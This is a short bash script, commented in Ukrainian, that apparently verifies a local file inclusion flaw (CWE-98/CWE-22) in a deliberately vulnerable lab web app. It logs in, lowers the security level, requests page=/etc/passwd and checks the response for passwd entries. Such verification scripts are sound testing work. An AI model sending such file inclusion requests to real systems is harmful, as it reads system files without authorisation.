#!/usr/bin/env bash
# V-05 CWE-98/CWE-22: включення локального файлу (fi, low).
set -euo pipefail; cd "$(dirname "$0")"; source ./_lib.sh
JAR=$(mktemp); trap 'rm -f "$JAR"' EXIT
login "$JAR"; set_level "$JAR" low
echo "[V-05] GET /vulnerabilities/fi/?page=/etc/passwd  (security=low)"
RESP=$(curl -s -b "$JAR" "$BASE/vulnerabilities/fi/?page=/etc/passwd")
echo "$RESP" | grep -E '^(root|www-data):' | head -5
if echo "$RESP" | grep -q 'root:x:0:0'; then echo "[V-05] ПІДТВЕРДЖЕНО: прочитано /etc/passwd контейнера через include()"; else echo "[V-05] не відтворено (ймовірно, виправлено)"; exit 1; fi
